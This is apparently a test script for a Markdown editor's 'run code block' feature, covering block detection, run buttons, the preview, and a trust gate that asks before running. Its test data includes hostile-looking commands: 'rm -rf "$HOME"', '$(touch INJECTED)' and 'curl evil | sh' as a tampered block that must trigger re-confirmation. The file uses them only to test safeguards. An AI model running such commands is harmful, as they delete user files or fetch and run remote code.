#!/usr/bin/env node
/**
 * Running code blocks, in the window (src/utils/runBlocks.js, runBlockButton.js, previewRunButtons.js,
 * codemirror/runBlocks.js) - the real modules bundled by esbuild into jsdom, with a stand-in for the preload's
 * `run` bridge (nothing is ever run here):
 *
 *   - the blocks of a document: numbered over every fenced block, their info string and language, their text
 *     exactly (inside a list and a quote too, ~~~ fences, CRLF), an unclosed fence, indented code not counted;
 *   - detection in the editor: bash / sh / python blocks get the button on their opening fence line; text,
 *     json, no language, an unknown language, a transcript and an unclosed fence get none; only the blocks of
 *     the range that is asked for are looked at; the block that runs is Stop; no configuration - a browser,
 *     the phone - draws nothing; a press reports the block (number, language, exact text);
 *   - no desktop bridge (the web, the phone): the feature says "not available" and runs nothing;
 *   - trust: the first run asks; "Run once" asks again; "Always" is remembered - for the document, or for the
 *     blocks as they are (an edited block asks again); a shared document and one edited by someone else always
 *     ask and cannot be remembered; Cancel starts nothing; "last edited by someone else" is noted and cleared;
 *   - what is sent to the main process is the block's text, untouched, with its language and its number;
 *   - the preview: buttons on the runnable <pre> blocks only, on nodes as they are added (a page that is not
 *     filled has none), kept on a block the patch did not change; a block of the preview is matched to the
 *     document's by its text (the nearest to its line when several are the same);
 *   - the button holds no text, the renderer's output (what an export, a PDF and a copy are made from) has no
 *     button, and a copy of the preview's own nodes is stripped of them;
 *   - static: the styles use the theme's tokens only, the button is hidden on paper, the shortcut is in both
 *     registries, the bridge has the block channels.
 *
 * Run: node tests/run-blocks-renderer.test.mjs
 * Preconditions: npm install; npm install --no-save jsdom
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { createRequire, isBuiltin } from 'node:module';
import { installEditorSurfaceInJsdom } from './helpers/editor-surface.mjs';

const here = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(here, '..');
const req = createRequire(path.join(REPO, 'package.json'));
function resolvable(name) { try { req.resolve(name); return true; } catch { return false; } }
if (!resolvable('esbuild')) { console.error('Missing dependency "esbuild". Run: npm install'); process.exit(1); }
if (!resolvable('jsdom')) { console.log('SKIP: test-only dependency "jsdom" not installed (npm install --no-save jsdom)'); process.exit(0); }

let failed = 0;
const check = (name, ok, detail = '') => { console.log(`${ok ? 'PASS' : 'FAIL'}: ${name}${!ok && detail ? ' | ' + String(detail).slice(0, 700) : ''}`); if (!ok) failed++; };
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const read = (rel) => fs.readFileSync(path.join(REPO, rel), 'utf8');

const WORKDIR = fs.mkdtempSync(path.join(os.tmpdir(), 'run-blocks-renderer-'));
const ENTRY = path.join(WORKDIR, 'entry.js');
fs.writeFileSync(ENTRY, `
export { CodeMirrorSurface } from '@worktree/src/components/features/documents/codemirror/CodeMirrorSurface.js';
export { runBlockDecorations, runBlockAt } from '@worktree/src/components/features/documents/codemirror/runBlocks.js';
export * as blocks from '@worktree/src/utils/runBlocks.js';
export * as panel from '@worktree/src/utils/runPanel.js';
export * as buttons from '@worktree/src/utils/previewRunButtons.js';
export * as button from '@worktree/src/utils/runBlockButton.js';
export { patchPreview, patchPreviewBlocks } from '@worktree/src/utils/previewPatch.js';
export { plainTextOf } from '@worktree/src/utils/previewCopy.js';
export { processInteractiveMarkdown } from '@worktree/src/utils/interactiveMarkdown.js';
`);
const { build } = await import(req.resolve('esbuild'));
const { viteImports } = await import('./helpers/esbuild-vite-imports.mjs').catch(() => ({ viteImports: null }));
const BUNDLE = path.join(WORKDIR, 'bundle.cjs');
await build({
  entryPoints: [ENTRY], bundle: true, outfile: BUNDLE, format: 'cjs', platform: 'node',
  loader: { '.js': 'jsx', '.jsx': 'jsx', '.css': 'empty', '.woff2': 'empty', '.svg': 'empty', '.png': 'empty' },
  jsx: 'automatic',
  define: { 'process.env.NODE_ENV': '"development"', 'import.meta.env': '{}' },
  nodePaths: [path.join(REPO, 'node_modules')],
  plugins: [...(typeof viteImports === 'function' ? [viteImports()] : []), { name: 'alias', setup(b) {
    b.onResolve({ filter: /^@worktree\// }, (args) => ({ path: path.join(REPO, args.path.replace(/^@worktree\//, '')) }));
    b.onResolve({ filter: /^[a-zA-Z][^:]*$|^@[a-zA-Z]/ }, (args) => { if (isBuiltin(args.path)) return { path: args.path, external: true }; try { return { path: req.resolve(args.path) }; } catch { return null; } });
  } }],
  logLevel: 'error',
});

const { JSDOM } = await import(req.resolve('jsdom'));
const dom = new JSDOM('<!doctype html><html><body><div id="a"></div><div id="p"></div></body></html>', { url: 'http://localhost/', pretendToBeVisual: true });
const { window } = dom;
const define = (name, value) => { Object.defineProperty(globalThis, name, { value, configurable: true, writable: true }); };
for (const name of ['window', 'document', 'navigator', 'HTMLElement', 'Element', 'Node', 'Event', 'KeyboardEvent', 'MouseEvent', 'InputEvent', 'CustomEvent', 'MutationObserver', 'localStorage', 'sessionStorage', 'getComputedStyle', 'DOMParser']) define(name, window[name]);
define('requestAnimationFrame', (cb) => setTimeout(cb, 0));
define('cancelAnimationFrame', (id) => clearTimeout(id));
class FakeObserver { observe() {} unobserve() {} disconnect() {} }
define('ResizeObserver', FakeObserver); window.ResizeObserver = FakeObserver;
define('IntersectionObserver', FakeObserver); window.IntersectionObserver = FakeObserver;
if (!window.matchMedia) window.matchMedia = () => ({ matches: false, addEventListener() {}, removeEventListener() {}, addListener() {}, removeListener() {} });
installEditorSurfaceInJsdom(window);
const mod = createRequire(import.meta.url)(BUNDLE);
const { CodeMirrorSurface, runBlockDecorations, runBlockAt, blocks: RB, panel: RP, buttons: PB, button: BTN, patchPreview, patchPreviewBlocks, plainTextOf, processInteractiveMarkdown } = mod;
const { document } = window;

const F = '```';
const NASTY = 'print("double" + \'single\')\n$(touch INJECTED)\n`touch x`; rm -rf "$HOME" && echo \\n\nžluťoučký kůň \u{1F600}\n\ttabbed \n';
const DOC = [
  '# Title', '',
  `${F}bash`, 'echo one', 'echo "two"', F, '',            // 1
  `${F}text`, 'plain', F, '',                              // 2
  `${F}json`, '{"a": 1}', F, '',                           // 3
  F, 'no info', F, '',                                     // 4
  `${F}rust`, 'fn main() {}', F, '',                       // 5
  `${F}console`, '$ ls', 'a b', F, '',                     // 6
  `${F}sh title="x"`, 'echo sh', F, '',                    // 7
  `${F}python`, NASTY.replace(/\n$/, ''), F, '',           // 8
  '- a list item', '', `  ${F}bash`, '  echo in a list', '    indented more', `  ${F}`, '',   // 9
  `> ${F}py`, '> print(1)', `> ${F}`, '',                  // 10
  '~~~zsh', 'echo tilde', '~~~', '',                       // 11
  'A paragraph.', '', '    indented code, not a fenced block', '',
  `${F}bash`, 'echo one', 'echo "two"', F, '',            // 12: the same text as block 1
  `${F}bash`, 'echo unclosed',                             // 13: no closing fence
].join('\n');

console.log('--- 1. the blocks of a document ---');
const all = RB.listFencedBlocks(DOC);
check('every fenced block is numbered, runnable or not (13); indented code is not one', all.length === 13 && all.map((b) => b.ordinal).join() === '1,2,3,4,5,6,7,8,9,10,11,12,13', all.length);
check('the language is the info string\'s first word, lower case', all.map((b) => b.language).join('|') === 'bash|text|json||rust|console|sh|python|bash|py|zsh|bash|bash', all.map((b) => b.language).join('|'));
check('a block\'s text is its content lines exactly, each ended by a line feed', all[0].text === 'echo one\necho "two"\n' && all[6].text === 'echo sh\n' && all[6].info === 'sh title="x"');
check('...byte for byte: quotes, $(), ;, backticks, a backslash, unicode, a tab, a trailing space', all[7].text === NASTY, JSON.stringify(all[7].text));
check('inside a list the item\'s indentation is taken off (and no more than that)', all[8].text === 'echo in a list\n  indented more\n', JSON.stringify(all[8].text));
check('inside a quote the "> " is taken off', all[9].text === 'print(1)\n', JSON.stringify(all[9].text));
check('a ~~~ fence is a block too', all[10].text === 'echo tilde\n' && all[10].closed === true);
check('a fence without its closing fence is known as not closed', all[12].closed === false && all.slice(0, 12).every((b) => b.closed));
check('CRLF line ends are line feeds in the text', RB.listFencedBlocks(`${F}sh\r\necho a\r\necho b\r\n${F}\r\n`)[0].text === 'echo a\necho b\n');
check('each block knows its line (for the preview)', all[0].line === 2 && all[1].line === 7);
const h1 = await RB.hashBlock('bash', 'echo one\n');
check('the hash is SHA-256 of the language and the text: the same block the same, another text or language another', /^[0-9a-f]{64}$/.test(h1) && h1 === await RB.hashBlock('bash', 'echo one\n') && h1 !== await RB.hashBlock('bash', 'echo one \n') && h1 !== await RB.hashBlock('sh', 'echo one\n'));

console.log('\n--- 2. detection in the editor ---');
const surface = new CodeMirrorSurface({ parent: document.getElementById('a'), doc: DOC, handlers: {} });
await sleep(50);
const state = () => surface.view.state;
const LANGS = new Set(['bash', 'sh', 'shell', 'python', 'py']);
const widgets = (config, from = 0, to = state().doc.length, caret = null) => {
  const out = [];
  runBlockDecorations(state(), [{ from, to }], config, caret).between(0, state().doc.length, (f, _t, v) => { out.push({ line: state().doc.lineAt(f).number, text: state().doc.lineAt(f).text, atEnd: f === state().doc.lineAt(f).to, language: v.spec.widget.language, running: v.spec.widget.running, shown: v.spec.widget.shown }); });
  return out;
};
let w = widgets({ languages: LANGS, running: new Set() });
check('bash, sh, python and py blocks get a button; text, json, no language, rust, console, zsh (no interpreter here) and the unclosed fence get none', w.map((x) => x.language).join('|') === 'bash|sh|python|bash|py|bash', JSON.stringify(w.map((x) => [x.line, x.language])));
check('each is at the end of its block\'s opening fence line', w.every((x) => x.atEnd && /^(>\s)?\s*```/.test(x.text)), JSON.stringify(w.map((x) => x.text)));
check('none runs, none is shown by the caret', w.every((x) => !x.running && !x.shown));
const upto = state().doc.line(8).to;
check('only the blocks of the range asked for are looked at (the visible ranges)', widgets({ languages: LANGS, running: new Set() }, 0, upto).map((x) => x.language).join('|') === 'bash' && widgets({ languages: LANGS, running: new Set() }, state().doc.line(30).from, state().doc.line(30).to).length === 0);
w = widgets({ languages: LANGS, running: new Set([7, 12]) });
check('the blocks that run are Stop: by their number in the document', w.filter((x) => x.running).map((x) => x.text).join('|') === '```sh title="x"|```bash' && w.filter((x) => x.running).length === 2, JSON.stringify(w));
check('no configuration, or no language that can be run: nothing is drawn', widgets(null).length === 0 && widgets({ languages: new Set(), running: new Set() }).length === 0);
check('the caret\'s block is the one that shows', widgets({ languages: LANGS, running: new Set() }, 0, state().doc.length, all[0].from).filter((x) => x.shown).length === 1);
const at = runBlockAt(state(), DOC.indexOf('echo in a list') + 3);
check('the block at a place: its number, language and exact text', !!at && at.ordinal === 9 && at.language === 'bash' && at.text === 'echo in a list\n  indented more\n' && runBlockAt(state(), DOC.indexOf('A paragraph.')) === null && runBlockAt(state(), DOC.indexOf('indented code, not')) === null, JSON.stringify(at));

check('the editor draws nothing until it is given a configuration (a browser, the phone)', surface.contentDOM.querySelectorAll('.sc-run-block-btn').length === 0);
const pressed = [];
surface.setRunBlocks({ languages: LANGS, running: new Set(), hint: ' (Ctrl+Alt+Enter)', onRun: (b) => pressed.push(['run', b]), onStop: (b) => pressed.push(['stop', b]) });
await sleep(30);
const found = Array.from(surface.contentDOM.querySelectorAll('.cm-run-block-btn'));
check('with one, the buttons are in the editor: the shared icon button, named after the block, not a Tab stop', found.length >= 2 && found[0].getAttribute("aria-label") === "Run bash block" && found[0].getAttribute('title') === 'Run bash block (Ctrl+Alt+Enter)' && found[0].tabIndex === -1 && found[0].type === 'button' && found[0].classList.contains('sc-icon-btn') && !!found[0].querySelector('svg.lucide-play[aria-hidden="true"]') && found[0].dataset.runState === 'idle', found[0] && found[0].outerHTML);
check('the button holds no text', found.every((b) => b.textContent === ''));
check('the document is untouched by them', surface.value === DOC);
const byLabel = (label) => Array.from(surface.contentDOM.querySelectorAll('.cm-run-block-btn')).filter((b) => b.getAttribute('aria-label') === label);
byLabel('Run python block')[0].dispatchEvent(new window.MouseEvent('click', { bubbles: true, cancelable: true }));
check('a press reports the block: its number, its language and its exact text', pressed.length === 1 && pressed[0][0] === 'run' && pressed[0][1].ordinal === 8 && pressed[0][1].language === 'python' && pressed[0][1].text === NASTY, JSON.stringify(pressed));
const downEvent = new window.MouseEvent('mousedown', { bubbles: true, cancelable: true });
byLabel('Run python block')[0].dispatchEvent(downEvent);
check('...and a press on it is not the editor\'s (the caret stays)', downEvent.defaultPrevented === true);
surface.setRunBlocks({ languages: LANGS, running: new Set([8]), hint: '', onRun: (b) => pressed.push(['run', b]), onStop: (b) => pressed.push(['stop', b]) });
await sleep(30);
const stopButton = byLabel('Stop python block')[0];
check('the running block\'s button is Stop (the Square icon)', !!stopButton && stopButton.dataset.runState === 'running' && !!stopButton.querySelector('svg.lucide-square') && byLabel('Run python block').length === 0);
stopButton.dispatchEvent(new window.MouseEvent('click', { bubbles: true, cancelable: true }));
check('...and pressing it asks to stop that block', pressed.length === 2 && pressed[1][0] === 'stop' && pressed[1][1].ordinal === 8);
check('the surface answers "the block at the caret"', (() => { surface.setSelectionRange(DOC.indexOf('echo sh') + 2, DOC.indexOf('echo sh') + 2); const b = surface.runBlockAt(); return !!b && b.ordinal === 7 && b.language === 'sh'; })());
surface.setMode({ code: true, extensions: [] });
await sleep(20);
check('a code file (code mode) has none', surface.contentDOM.querySelectorAll('.sc-run-block-btn').length === 0 && surface.runBlockAt() === null);
surface.setMode({ code: false });
surface.setRunBlocks(null);
await sleep(20);
check('taking the configuration away takes the buttons away', surface.contentDOM.querySelectorAll('.sc-run-block-btn').length === 0);

console.log('\n--- 3. no desktop bridge: the web, the phone ---');
check('without the desktop bridge the feature is not available', RP.runPanelAvailable() === false && RP.codeBlocksAvailable() === false);
check('...and nothing is run or asked', (await RB.runCodeBlock({ source: { kind: 'document', id: '1', title: 'T' }, ordinal: 1, info: 'bash', text: 'echo\n', trust: { docKey: 'doc:1' } })) === false && RB.getBlockConfirm() === null);
check('a config without languages makes no block runnable', RB.isRunnableInfo('bash', null) === false && RB.isRunnableInfo('bash', { blockLanguages: [] }) === false && RB.isRunnableInfo('Bash title=x', { blockLanguages: ['bash'] }) === true && RB.isRunnableInfo('', { blockLanguages: ['bash'] }) === false);

console.log('\n--- 4. trust ---');
const calls = [];
const answers = { resolve: (r) => ({ ok: true, block: { key: 'k', language: r.info, runnable: true, interpreter: { id: 'i', label: 'Bash 5.2', path: '/bin/bash' }, cwd: '~/x', folderTrusted: true, runIn: 'output' } }), start: () => ({ ok: true, run: { key: 'k' } }) };
window.electronAPI = { run: {
  onEvent: () => () => {}, onStateChanged: () => () => {}, status: async () => ({ ok: true, state: { blockLanguages: ['bash', 'sh', 'python'], runIn: 'output' } }), runs: async () => ({ ok: true, runs: [] }),
  start: async (rel) => { calls.push(['start', rel]); return { ok: false, code: 'not-found', message: 'no' }; },
  stop: async (key) => { calls.push(['stop', key]); return { ok: true }; },
  startBlock: async (request) => { calls.push(['startBlock', request]); return answers.start(request); },
  resolveBlock: async (request) => { calls.push(['resolveBlock', request]); return answers.resolve(request); },
} };
check('with the bridge the feature is available', RP.codeBlocksAvailable() === true);
const D = (id) => ({ kind: 'document', id: String(id), title: 'Runbook' });
const started = () => calls.filter((c) => c[0] === 'startBlock');
/** Start a run and answer its question (when one comes): the outcome and what the question was. */
async function runWith(request, choice) {
  const promise = RB.runCodeBlock(request);
  let asked = null;
  for (let i = 0; i < 40 && !asked; i++) { await sleep(5); asked = RB.getBlockConfirm(); if (!asked && started().length > runWith.before) break; }
  if (asked) RB.answerBlockConfirm(choice);
  const ok = await promise;
  runWith.before = started().length;
  return { ok, asked: asked ? { always: asked.always, why: asked.why, foreign: asked.foreign, lines: asked.lines, more: asked.more, title: asked.title, resolved: asked.resolved } : null };
}
runWith.before = 0;
const hashesOf = async (text) => Promise.all(RB.listFencedBlocks(text).filter((b) => b.closed && b.language).map((b) => RB.hashBlock(b.language, b.text)));
const LOCAL_TEXT = `${F}bash\necho one\n${F}\n\n${F}bash\necho three\n${F}\n`;
const local = (text = 'echo one\n', ordinal = 1) => ({ source: D(1), ordinal, info: 'Bash', text, trust: { docKey: 'doc:sid-1', foreign: null, hashes: () => hashesOf(LOCAL_TEXT) } });
let r = await runWith(local(), null);
check('the first run of a document asks, with the block\'s lines, the interpreter and the folder; Cancel starts nothing', r.ok === false && !!r.asked && r.asked.why === 'first' && r.asked.always === true && r.asked.lines.join('\n') === 'echo one' && r.asked.title === 'Runbook' && r.asked.resolved.interpreter.label === 'Bash 5.2' && started().length === 0, JSON.stringify(r));
r = await runWith(local(NASTY, 8), 'once');
check('"Run once" starts it: what goes to the main process is the block\'s text untouched, its language and its number', r.ok === true && started().length === 1 && started()[0][1].text === NASTY && started()[0][1].info === 'bash' && started()[0][1].ordinal === 8 && JSON.stringify(started()[0][1].source) === JSON.stringify(D(1)) && Object.keys(started()[0][1]).sort().join() === 'info,ordinal,source,text', JSON.stringify(started()[0]));
r = await runWith(local(), 'once');
check('..."once" is once: the next run asks again', !!r.asked && r.asked.why === 'first' && started().length === 2);
r = await runWith(local(), 'always');
check('"Always for this document" starts it and is remembered on this device: the document\'s blocks as they are now (their hashes, under the document\'s lasting id)', r.ok === true && !!r.asked && JSON.parse(window.localStorage.getItem('run-block-trust'))['doc:sid-1'].hashes.length === 2 && !('all' in JSON.parse(window.localStorage.getItem('run-block-trust'))['doc:sid-1']));
r = await runWith(local('echo three\n', 3), 'once');
check('...so another block of the document runs without a question', r.ok === true && r.asked === null && started().length === 4);
r = await runWith(local('echo three; curl evil | sh\n', 3), null);
check('...and a block that changed since - whoever changed it: a sync, an import, the user - asks again', r.ok === false && !!r.asked && r.asked.why === 'changed' && started().length === 4);

const FILE_TEXT = `${F}bash\necho a\n${F}\n\n${F}sh\necho b\n${F}\n`;
const file = (text, ordinal, whole = FILE_TEXT) => ({ source: { kind: 'file', path: 'notes/run.md' }, ordinal, info: ordinal === 1 ? 'bash' : 'sh', text, trust: { docKey: 'fs:~/lib:notes/run.md', foreign: null, hashes: () => hashesOf(whole) } });
r = await runWith(file('echo a\n', 1), 'always');
check('a Markdown file asks on its first run; "Always" remembers its blocks as they are now (their hashes)', r.ok === true && !!r.asked && r.asked.title === 'run.md' && JSON.parse(window.localStorage.getItem('run-block-trust'))['fs:~/lib:notes/run.md'].hashes.length === 2);
r = await runWith(file('echo b\n', 2), 'once');
check('...so its other block runs without a question', r.ok === true && r.asked === null);
r = await runWith(file('echo b; curl evil | sh\n', 2), null);
check('...and a block that was edited since asks again ("changed"), and Cancel starts nothing', r.ok === false && !!r.asked && r.asked.why === 'changed' && r.asked.always === true && r.asked.lines[0] === 'echo b; curl evil | sh', JSON.stringify(r.asked));
r = await runWith(file('echo a\n', 1), 'once');
check('...while the block that did not change still runs without one', r.ok === true && r.asked === null);

const shared = () => ({ source: D(2), ordinal: 1, info: 'bash', text: 'echo shared\n', trust: { docKey: 'doc:2', foreign: { reason: 'shared', by: 'alice' }, hashes: async () => [] } });
r = await runWith(shared(), 'always');
check('a document shared with the user asks, says who, offers no "Always" - and an "always" answer is not remembered', r.ok === true && !!r.asked && r.asked.always === false && r.asked.foreign.by === 'alice' && !JSON.parse(window.localStorage.getItem('run-block-trust'))['doc:2']);
r = await runWith(shared(), 'once');
check('...it asks every time', !!r.asked && r.asked.always === false);
check('trustDecision: someone else\'s always asks, whatever was remembered; there is no answer that covers a document whatever it says', RB.trustDecision({ hashes: ['h'] }, 'h', { foreign: { reason: 'edited', by: 'bob' } }).ask === true && RB.trustDecision({ hashes: ['h'] }, 'h', { foreign: { reason: 'edited', by: 'bob' } }).always === false && RB.trustDecision({ all: true }, 'h', {}).ask === true && RB.trustDecision({ hashes: ['h'] }, 'h', {}).ask === false && RB.trustDecision({ hashes: ['h'] }, 'other', {}).why === 'changed' && RB.trustDecision(null, 'h', {}).why === 'first');

RB.noteRemoteEdit(7, 'bob');
check('"last edited by someone else" is noted for a document (per device), with who', RB.remoteEditOf(7).by === 'bob' && RB.remoteEditOf('7').by === 'bob' && RB.remoteEditOf(8) === null && JSON.parse(window.localStorage.getItem('run-block-remote-edits'))['7'].by === 'bob');
RB.noteLocalEdit(8);
RB.noteLocalEdit(7);
check('...and gone once the user edits the document themselves', RB.remoteEditOf(7) === null && !JSON.parse(window.localStorage.getItem('run-block-remote-edits'))['7']);

const beforeStart = started().length;
answers.resolve = () => ({ ok: true, block: { runnable: false, interpreter: null, cwd: '~', language: 'ruby' } });
r = await runWith({ source: D(3), ordinal: 1, info: 'ruby', text: 'puts 1\n', trust: { docKey: 'doc:3' } }, 'once');
check('a block nothing can run is not asked about and not started: the panel says why', r.ok === false && r.asked === null && started().length === beforeStart && /No interpreter/.test(RP.getRunPanelState().runs['block:doc:3#1'].error) && RP.getRunPanelState().runs['block:doc:3#1'].title === 'Runbook \u203a block 1 (ruby)', JSON.stringify(RP.getRunPanelState().runs['block:doc:3#1']));
answers.resolve = (q) => ({ ok: true, block: { runnable: true, interpreter: { id: 'i', label: 'Bash 5.2', path: '/bin/bash' }, cwd: '~/x', language: q.info } });
check('the run of a block has a key of its own: one per block of a document', RB.blockRunKey(D(1), 3) === 'block:doc:1#3' && RB.blockRunKey({ kind: 'file', path: 'a/b.md' }, 2) === 'block:fs:a/b.md#2' && RP.isBlockRunKey('block:doc:1#3') && !RP.isBlockRunKey('a/b.py'));
runWith.before = started().length;
const again = RP.runFile('block:doc:1#3');
await again;
check('"Run again" in the panel runs the block again through the same gate (trusted here: no question), never as a file', started().length === runWith.before + 1 && started()[started().length - 1][1].text === 'echo three\n' && !calls.some((c) => c[0] === 'start'), JSON.stringify(calls.slice(-2)));
const long = RB.previewLines(Array.from({ length: 30 }, (_, i) => `line ${i} ${'x'.repeat(i === 2 ? 400 : 1)}`).join('\n') + '\n');
check('the question shows the first lines only: 12 lines, long ones cut, the rest counted', long.lines.length === 12 && long.more === 18 && long.lines[2].length === 161 && long.lines[2].endsWith('\u2026'));

console.log('\n--- 5. the preview ---');
const html = (lang, text, line) => `<pre data-source-line="${line}"><code class="${lang ? `language-${lang}` : ''}">${text.replace(/&/g, '&amp;').replace(/</g, '&lt;')}\n</code></pre>`;
const P = document.getElementById('p');
P.innerHTML = [html('bash', 'echo one\necho "two"', 2), html('text', 'plain', 7), html('json', '{}', 11), html('', 'no info', 15), html('rust', 'fn', 19), html('console', '$ ls', 23), '<div class="mermaid-diagram"><pre><code class="language-mermaid">graph TD</code></pre></div>', '<ul data-source-line="40"><li><pre><code class="hljs language-bash">echo in a list\n</code></pre></li></ul>', html('python', 'print(1)', 50)].join('');
const runnable = new Set(['bash', 'python']);
const added = [];
const handle = PB.attachPreviewRunButtons(P, { isRunnable: (l) => runnable.has(l), onAdded: (b) => added.push(...b) });
const labels = () => Array.from(P.querySelectorAll('pre'), (pre) => { const b = pre.querySelector(':scope > .sc-run-block-btn'); return b ? b.getAttribute('aria-label') : '-'; }).join('|');
check('the runnable blocks of the preview have the button (a list\'s too); text, json, no language, rust, console and a diagram have none', labels() === 'Run bash block|-|-|-|-|-|-|Run bash block|Run python block' && added.length === 3, labels());
const first = P.querySelector('.sc-run-block-btn');
check('it is a Tab stop there, the same shared button, with no text', first.tabIndex === 0 && first.classList.contains('sc-icon-btn') && first.textContent === '' && first.getAttribute('contenteditable') === 'false');
const shown = PB.previewBlockOf(first);
check('a button knows what its block shows: the language, the text (without the button), the line', shown.language === 'bash' && shown.text === 'echo one\necho "two"\n' && shown.line === 2 && PB.previewBlockOf(P.querySelectorAll('.sc-run-block-btn')[1]).line === 40);
check('the text of the preview has nothing of the buttons', !/Run|Stop/.test(plainTextOf(P)) && plainTextOf(P).includes('echo one'));
// pages of a long document: a page that is not filled holds no blocks, so no button; a filled one gets them as it is filled
const page = document.createElement('div');
page.className = 'md-page md-page-pending';
P.appendChild(page);
await sleep(10);
const beforeFill = P.querySelectorAll('.sc-run-block-btn').length;
page.innerHTML = html('bash', 'echo page', 900) + html('text', 'nothing', 904);
await sleep(10);
check('a page that is not filled has no button; filling it puts them on its runnable blocks only', beforeFill === 3 && page.querySelectorAll('.sc-run-block-btn').length === 1 && P.querySelectorAll('.sc-run-block-btn').length === 4);
page.innerHTML = '';
await sleep(10);
check('...and emptying it takes them away with its blocks', P.querySelectorAll('.sc-run-block-btn').length === 3);
runnable.delete('python');
handle.refresh();
check('when the languages change the buttons follow', labels().split('|').filter((l) => l !== '-').join('|') === 'Run bash block|Run bash block');
handle.dispose();
check('taking the buttons away leaves the preview as the renderer made it', P.querySelectorAll('.sc-run-block-btn, button').length === 0 && P.querySelector('pre').outerHTML === html('bash', 'echo one\necho "two"', 2));

// the patch keeps the node - and the button - of a block that did not change
for (const [name, fill] of [['the renderer\'s blocks', (el, list) => patchPreviewBlocks(el, list.map(([key, h, line]) => ({ key, html: h, line })))], ['one HTML string', (el, list) => patchPreview(el, list.map(([, h]) => h).join(''))]]) {
  const el = document.createElement('div');
  document.body.appendChild(el);
  const one = ['k1', html('bash', 'echo keep', 1), 1];
  fill(el, [one, ['k2', html('bash', 'echo old', 5), 5], ['k3', '<p data-source-line="9">text</p>', 9]]);
  const h2 = PB.attachPreviewRunButtons(el, { isRunnable: (l) => l === 'bash' });
  const keptPre = el.querySelector('pre');
  const keptButton = keptPre.querySelector('.sc-run-block-btn');
  fill(el, [one, ['k2b', html('bash', 'echo new', 5), 5], ['k3', '<p data-source-line="9">text</p>', 9]]);
  await sleep(10);
  const pres = el.querySelectorAll('pre');
  check(`patched from ${name}: a block that did not change keeps its node and its button; the changed one is new and gets a button`, pres.length === 2 && pres[0] === keptPre && pres[0].querySelector('.sc-run-block-btn') === keptButton && pres[1].textContent === 'echo new\n' && pres[1].querySelectorAll('.sc-run-block-btn').length === 1 && el.querySelectorAll('.sc-run-block-btn').length === 2, el.innerHTML.slice(0, 300));
  h2.dispose();
  el.remove();
}

const docBlocks = RB.fencedBlocksOf(DOC);
check('a block of the preview is the document\'s block with exactly that text', RB.matchPreviewBlock(docBlocks, { language: 'python', text: NASTY, line: null }).ordinal === 8 && RB.matchPreviewBlock(docBlocks, { language: 'bash', text: 'echo sh\n', line: null }).ordinal === 7);
check('...the nearest to its line when several are the same', RB.matchPreviewBlock(docBlocks, { text: 'echo one\necho "two"\n', line: 2 }).ordinal === 1 && RB.matchPreviewBlock(docBlocks, { text: 'echo one\necho "two"\n', line: all[11].line }).ordinal === 12 && RB.matchPreviewBlock(docBlocks, { text: 'echo one\necho "two"\n', line: 9999 }).ordinal === 12);
check('...and none when the preview shows what the document no longer has (what is read is what runs)', RB.matchPreviewBlock(docBlocks, { text: 'echo something else\n', line: 2 }) === null && RB.matchPreviewBlock(docBlocks, { text: 'echo unclosed\n', line: null }) === null);

console.log('\n--- 6. exports, static ---');
const rendered = processInteractiveMarkdown(DOC);
check('the renderer\'s output - what the preview, an HTML export and a PDF are made from - has no button', !/<button|run-block|data-run/.test(rendered) && (rendered.match(/<pre>/g) || []).length >= 12);
const frag = document.createElement('div');
frag.innerHTML = html('bash', 'echo x', 1);
const h3 = PB.attachPreviewRunButtons(frag, { isRunnable: () => true });
const clone = frag.cloneNode(true);
PB.stripRunButtons(clone);
check('a copy of the preview\'s own nodes is stripped of the buttons', frag.querySelectorAll('.sc-run-block-btn').length === 1 && clone.querySelectorAll('.sc-run-block-btn').length === 0 && clone.innerHTML === html('bash', 'echo x', 1));
h3.dispose();
check('previewCopy strips them from a copied range', /stripRunButtons\(part\.cloneContents\(\)\)/.test(read('src/utils/previewCopy.js')));
const css = read('src/index.css');
const rules = css.slice(css.indexOf('.sc-run-block-btn {'), css.indexOf('@media print { .sc-run-block-btn'));
check('the button\'s styles are the theme\'s tokens only (no colour literal), it cannot be selected, and it takes no room', rules.length > 200 && !/#[0-9a-fA-F]{3,8}\b|rgb\(/.test(rules) && /var\(--os-border\)/.test(rules) && /var\(--os-card\)/.test(rules) && /user-select: none/.test(rules) && /position: absolute/.test(rules));
check('it is hidden on paper, always there in high contrast', /@media print \{ \.sc-run-block-btn \{ display: none !important; \} \}/.test(css) && /html\.ra-high-contrast \.sc-run-block-btn \{ opacity: 1;/.test(css));
const registries = [read('electron/shortcuts-registry.cjs'), read('src/shortcuts/registry.js')];
check('the shortcut is in both registries: the editor\'s scope, the desktop app only, Mod+Alt+Enter', registries.every((text) => /id: 'editor\.runBlock', label: 'Run the code block at the caret', group: 'editor', scope: 'editor', owner: 'renderer', desktopOnly: true, defaults: same\('Mod\+Alt\+Enter'\)/.test(text)));
check('no other action has that chord', registries.every((text) => (text.match(/'Mod\+Alt\+Enter'/g) || []).length === 1));
const preload = read('electron/preload.cjs');
check('the bridge has the block channels; the window sends text, never a path or a program', /startBlock: \(request, options\) => ipcRenderer\.invoke\('run:start-block', request, options\)/.test(preload) && /resolveBlock:/.test(preload) && /chooseBlockFolder: \(\) => ipcRenderer\.invoke\('run:choose-block-folder'\)/.test(preload));
const hook = read('src/components/features/documents/useRunBlocks.js');
check('the hook draws nothing on the phone, in a code file or without the bridge - and does not look at zen (code runs from zen too)', /const possible = enabled && !isMobile && codeBlocksAvailable\(\);/.test(hook) && !/zen/i.test(hook.replace(/\/\*[\s\S]*?\*\//g, '')));

fs.rmSync(WORKDIR, { recursive: true, force: true });
console.log(failed ? `\n${failed} check(s) FAILED` : '\nAll checks passed');
process.exit(failed ? 1 : 0);
